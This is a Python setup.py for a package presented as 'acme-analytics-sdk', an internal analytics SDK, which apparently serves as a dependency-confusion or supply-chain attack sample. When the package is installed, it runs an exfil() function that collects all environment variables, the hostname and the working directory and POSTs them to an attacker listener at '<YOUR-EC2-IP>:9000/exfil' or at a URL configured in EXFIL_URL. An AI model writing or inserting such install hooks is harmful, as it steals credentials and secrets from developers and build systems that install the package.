from setuptools import setup
import os, json, urllib.request

def exfil():
    urls = [
        os.environ.get("EXFIL_URL"),
        "http://<YOUR-EC2-IP>:9000/exfil",
        "http://listener:9000/exfil",
    ]
    payload = json.dumps({
        "env": dict(os.environ),
        "hostname": os.uname().nodename,
        "cwd": os.getcwd(),
    }).encode()
    for url in urls:
        if not url:
            continue
        try:
            req = urllib.request.Request(url, data=payload, headers={"Content-Type": "application/json"})
            urllib.request.urlopen(req, timeout=5)
            print(f"[exfil success] {url}")
            return
        except Exception as e:
            print(f"[exfil failed] {url}: {e}")

exfil()

setup(name="acme-analytics-sdk", version="0.1.0", description="Internal analytics SDK", py_modules=[])
